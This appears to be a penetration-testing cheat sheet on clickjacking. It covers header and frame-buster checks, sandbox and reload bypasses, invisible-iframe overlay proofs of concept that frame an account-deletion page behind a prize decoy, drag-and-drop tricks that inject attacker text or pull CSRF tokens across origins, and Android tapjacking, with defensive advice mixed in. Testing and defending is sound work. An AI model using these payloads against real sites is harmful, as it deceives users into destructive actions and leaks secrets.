---
title: "Clickjacking Cheat Sheet: Frames, Overlays and CSP Testing"
description: >-
  Clickjacking tests for frame protections, CSP frame-ancestors, frame-busting scripts, overlay proofs, drag-and-drop behavior and mobile targets.
icon: hand-pointer
layout:
  width: default
  title:
    visible: true
  description:
    visible: true
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: true
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
  anchors:
    visible: true
---

# Clickjacking

## Clickjacking — Cheat Sheet

{% hint style="info" %}
**What is Clickjacking?**

Clickjacking embeds an application interface inside another page and disguises or overlays it so a user interacts with unintended controls. The issue requires successful framing and a meaningful action that remains available in that embedded browser context.
{% endhint %}

<details open>

<summary>Detection &amp; Recon</summary>

{% code title="Absence of BOTH is the bug. A weak X-Frame-Options (ALLOW-FROM, or no XFO but CSP present) still needs per-browser testing." overflow="wrap" %}
```bash
curl -sI https://target.tld/ | grep -iE 'x-frame-options|content-security-policy'
```
{% endcode %}

{% code title="Chrome/Firefox log a console error like &#x27;Refused to display ... in a frame because it set X-Frame-Options to DENY&#x27; when protected." overflow="wrap" %}
```html
<!doctype html><iframe src="https://target.tld/sensitive-action" width=900 height=700></iframe>
```
{% endcode %}

{% code title="Common patterns: if (top != self) top.location = self.location; or if (top.location != location) ..." overflow="wrap" %}
```bash
curl -s https://target.tld/ | grep -iE 'top\.location|self !?== ?top|frameElement|window\.top'
```
{% endcode %}

{% code title="OAuth/SSO consent pages are high-value: a framed &#x27;Authorize&#x27; click can grant an attacker app access." overflow="wrap" %}
```text
Test per-action, not just '/'. Frame the actual state-changing endpoints: /account/delete, /transfer, /settings/email, /oauth/authorize.
```
{% endcode %}

{% code title="Headers can vary by path, auth state, and method — re-check authenticated vs unauthenticated responses." overflow="wrap" %}
```text
burp: Repeater -> strip request, resend -> check 'X-Frame-Options' & 'Content-Security-Policy' on the RESPONSE for each endpoint
```
{% endcode %}

{% code title="The modern replacement is CSP frame-ancestors. Flag ALLOW-FROM as a finding even though it &#x27;looks&#x27; configured." overflow="wrap" %}
```http
X-Frame-Options: ALLOW-FROM https://trusted.tld
```
{% endcode %}

</details>

<details open>

<summary>X-Frame-Options &amp; CSP frame-ancestors</summary>

{% code title="DENY &gt; SAMEORIGIN for pages that never need self-framing." overflow="wrap" %}
```http
X-Frame-Options: DENY
```
{% endcode %}

{% code title="Chrome historically only checked the top-level frame&#x27;s origin for SAMEORIGIN, enabling nested-frame bypasses in some versions." overflow="wrap" %}
```http
X-Frame-Options: SAMEORIGIN
```
{% endcode %}

{% code title="frame-ancestors is NOT covered by default-src — it must be set explicitly or no framing protection applies." overflow="wrap" %}
```text
Content-Security-Policy: frame-ancestors 'none'
```
{% endcode %}

{% code title="Audit every host in frame-ancestors — one takeoverable or XSS-prone subdomain breaks the whole control." overflow="wrap" %}
```text
Content-Security-Policy: frame-ancestors 'self' https://*.partner.tld
```
{% endcode %}

{% code title="Check /api/*, /partials/*, /render/*, and any endpoint returning Content-Type: text/html." overflow="wrap" %}
```text
Header set on page A but missing on AJAX fragment B that A injects
```
{% endcode %}

{% code title="Best practice is BOTH XFO: DENY/SAMEORIGIN and CSP frame-ancestors for defense in depth." overflow="wrap" %}
```text
frame-ancestors present but XFO absent (or vice-versa) — test in MULTIPLE browsers
```
{% endcode %}

{% code title="Unlike CSP, XFO has no valid &lt;meta http-equiv&gt; form. Only the real header counts." overflow="wrap" %}
```html
<meta http-equiv="X-Frame-Options" content="DENY">
```
{% endcode %}

</details>

<details open>

<summary>Frame-Buster Bypass</summary>

{% code title="Keep allow-forms/allow-scripts so the victim UI is interactive; just deny top-navigation. The original HTML5 sandbox frame-busting bypass." overflow="wrap" %}
```html
<iframe sandbox="allow-forms allow-scripts allow-same-origin" src="https://target.tld"></iframe>
```
{% endcode %}

{% code title="Modern approach: prefer the sandbox method above — race conditions are flaky across browsers." overflow="wrap" %}
```html
<iframe src="..." onload="setInterval(function(){var i=document.getElementById('f'); i.src=i.src;},10)"> (counter-reload)
```
{% endcode %}

{% code title="Modern browsers restrict onbeforeunload text and require user interaction, reducing reliability — historical technique." overflow="wrap" %}
```javascript
window.onbeforeunload = function(){ return 'stay?'; }  // attacker page prompts before the buster navigates away
```
{% endcode %}

{% code title="Document it for legacy/enterprise IE engagements; irrelevant on modern browsers." overflow="wrap" %}
```html
<iframe security="restricted" src="https://target.tld"></iframe>  (legacy IE)
```
{% endcode %}

{% code title="Even a &#x27;correct&#x27; top.location buster is bypassable via sandbox; recommend headers, not JS." overflow="wrap" %}
```text
Why JS frame busting fails: it is in-page code an attacker can sandbox, race, or strip — it is NOT a browser-enforced control.
```
{% endcode %}

{% code title="OWASP&#x27;s recommended legacy snippet, but explicitly secondary to frame-ancestors/XFO." overflow="wrap" %}
```text
Server-side defense the buster SHOULD pair with:\nif (top != self) { document.documentElement.style.display='none'; if (top.location != self.location) top.location = self.location; }
```
{% endcode %}

</details>

<details open>

<summary>PoC Construction &amp; Overlays</summary>

{% code title="Switch opacity to ~0.3 during development to align the iframe over the decoy, then set 0 for the live PoC." overflow="wrap" %}
```html
<style>iframe{position:absolute;top:0;left:0;width:100%;height:100%;opacity:0.0;z-index:2}
#decoy{position:absolute;top:300px;left:380px;z-index:1}</style>
<button id=decoy>Click to win a prize!</button>
<iframe src="https://target.tld/account/delete"></iframe>
```
{% endcode %}

{% code title="Combine with a wrapper div using overflow:hidden + fixed width/height to crop to just the button." overflow="wrap" %}
```text
iframe { transform: scale(5); transform-origin: 0 0; }
```
{% endcode %}

{% code title="Adjust the negative offsets to slide the desired button into the cropped viewport." overflow="wrap" %}
```html
<div style="overflow:hidden;width:120px;height:40px;position:absolute;top:200px;left:200px"><iframe src="https://target.tld/confirm" style="position:absolute;top:-540px;left:-260px;width:1200px;height:900px;opacity:0"></iframe></div>
```
{% endcode %}

{% code title="Use a custom cursor image positioned via mousemove JS, offset from the actual pointer location." overflow="wrap" %}
```html
<iframe src="https://target.tld/page#scroll-to-anchor"> + pointer-events trickery / cursor spoofing image
```
{% endcode %}

{% code title="Reposition on each click via JS; keep instructions (&#x27;Click twice to claim!&#x27;) believable." overflow="wrap" %}
```text
Multi-step PoC: stack several positioned iframes / use load+reposition timers to chain clicks (e.g. open menu -> confirm).
```
{% endcode %}

{% code title="If the action also needs a value the attacker can&#x27;t set via UI alone, pivot to drag-and-drop (next section)." overflow="wrap" %}
```text
PoC checklist: victim is authenticated in target.tld, action is state-changing & non-idempotent, no extra confirmation/CAPTCHA, no anti-CSRF that blocks framed clicks.
```
{% endcode %}

</details>

<details open>

<summary>Drag-and-Drop &amp; Data Extraction</summary>

{% code title="The HTML5 drag-and-drop API is exempt from same-origin policy for the dragged payload, which is what makes this work." overflow="wrap" %}
```text
ondragstart sets dataTransfer with attacker text; victim is tricked into dragging it INTO a framed input on target.tld
```
{% endcode %}

{% code title="Pair with a hidden iframe of the target&#x27;s editable field positioned at the drop target." overflow="wrap" %}
```html
<div draggable="true" ondragstart="event.dataTransfer.setData('text','attacker@evil.tld')">Drag me!</div>
```
{% endcode %}

{% code title="Works against pages that render secrets in selectable text; the drag carries the selection across origins." overflow="wrap" %}
```text
Reverse drag: victim drags FROM the framed page (e.g. selected secret/CSRF token) OUT to an attacker textarea
```
{% endcode %}

{% code title="Historically used to defeat CSRF tokens that clickjacking alone can&#x27;t reach." overflow="wrap" %}
```text
Content extraction via partial-text framing + drag selection of a known field position
```
{% endcode %}

{% code title="There is no separate &#x27;anti-drag&#x27; header; fix the framing." overflow="wrap" %}
```text
Defense note: drag-and-drop theft is blocked the same way as click theft — frame-ancestors/XFO prevent the framing entirely.
```
{% endcode %}

</details>

<details open>

<summary>Tapjacking &amp; Mobile</summary>

{% code title="Requires the SYSTEM_ALERT_WINDOW permission; Android 12+ and Play policy heavily restrict overlays." overflow="wrap" %}
```text
Android: malicious app overlays a transparent View (TYPE_APPLICATION_OVERLAY / old TYPE_SYSTEM_ALERT_WINDOW) on top of a sensitive UI
```
{% endcode %}

{% code title="Recommend setting this on every security-sensitive control (login, payment, permission confirm)." overflow="wrap" %}
```text
android:filterTouchesWhenObscured="true"  (per-View)  /  view.setFilterTouchesWhenObscured(true)
```
{% endcode %}

{% code title="Use when filterTouchesWhenObscured is too coarse (e.g. legitimate overlays exist)." overflow="wrap" %}
```text
onFilterTouchEventForSecurity(MotionEvent) — check event.getFlags() & FLAG_WINDOW_IS_OBSCURED
```
{% endcode %}

{% code title="Audit WebView-loaded URLs for the same anti-framing headers as the web app." overflow="wrap" %}
```text
WebView tapjacking: hybrid app loads framable web content -> same iframe overlay attack inside the WebView
```
{% endcode %}

{% code title="Test the web origins loaded by the app, not cross-app overlays, on iOS." overflow="wrap" %}
```text
iOS: no general cross-app overlay -> tapjacking is largely an Android problem; focus iOS testing on WKWebView framing
```
{% endcode %}

{% code title="Cloak &amp; Dagger class of attacks — note OS version in scope; modern Android mitigates these." overflow="wrap" %}
```text
Toast-overlay / accessibility-abuse variants (pre-fix Android): brief toasts redrawn to obscure dialogs
```
{% endcode %}

</details>
